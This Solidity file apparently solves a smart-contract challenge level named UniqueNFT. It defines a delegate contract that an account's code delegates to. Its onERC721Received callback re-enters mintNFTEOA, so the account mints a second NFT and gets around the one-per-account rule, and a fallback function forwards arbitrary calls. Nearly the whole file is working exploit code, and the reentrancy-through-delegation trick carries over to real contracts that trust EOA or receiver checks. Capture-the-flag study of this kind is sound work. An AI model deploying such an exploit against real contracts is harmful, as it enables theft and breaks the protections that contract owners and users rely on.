// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IUniqueNFT {
    function mintNFTEOA() external returns (uint256);
    function balanceOf(address account) external view returns (uint256);
}

/// Code an account delegates to. The level's mint checks the receiver
/// before it mints, and calls back into any receiver that has code. Delegated
/// code gives the account that callback, and inside it the account is still
/// both sender and origin, so it can start a second mint before the first
/// one lands.
contract UniqueNFTDelegate {
    bool entered;

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!entered) {
            entered = true;
            IUniqueNFT(msg.sender).mintNFTEOA();
        }
        return this.onERC721Received.selector;
    }

    /// The delegation entry: calldata is `(target, value, data)`.
    fallback() external payable {
        (address target, uint256 value, bytes memory data) =
            abi.decode(msg.data, (address, uint256, bytes));
        (bool ok,) = target.call{value: value}(data);
        require(ok, "call failed");
    }
}
